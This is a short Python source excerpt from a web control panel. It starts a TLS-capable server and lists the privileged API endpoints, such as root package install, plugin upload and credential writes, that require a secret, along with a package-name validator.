    server = _P._PanelHTTPServer(("0.0.0.0", args.port), _P.Handler)
    server.daemon_threads = True
    server.tls_context = _P._panel_tls_context()
    _P.log("面板服务已启动，端口 %s（tls=%s）"
        % (args.port, "on" if server.tls_context else "off"))
    server.serve_forever()


LOCAL_API_PREFIX = "/api/ai/"


LOCAL_APP_PREFIX = "/api/app-start"


LOCAL_VOICE_PREFIX = "/api/tv-voice"


SECRET_PATHS = frozenset((
    "/api/ai/config",          # 改 AI 上游 base/key
    "/api/tts/config",         # 改 TTS 音色（同一类"改配置就变味"的写）
    "/api/app-start",          # 以 root 启动任意已装包
    "/api/install",            # 以 root 装 fpk
    "/api/mediatv/login",      # 写 NAS 账号口令
    "/api/mediatv/save",       # 写影视服务器地址/凭据
    "/api/tv-plugins/upload",  # 审计 FNTV-15：上传即安装插件，等于让桌面
                               # 执行任意 Python，和"装 fpk"同一档
))


SECRET_POST_PATHS = frozenset((
    "/api/tv-plugins",
))


APP_PKG_RE = _P.re.compile(r"^[a-z0-9][a-z0-9._-]{0,63}$")


MUST_CHANGE_PATHS = frozenset((
    "/set-password",
    "/api/panel/change-password",
))
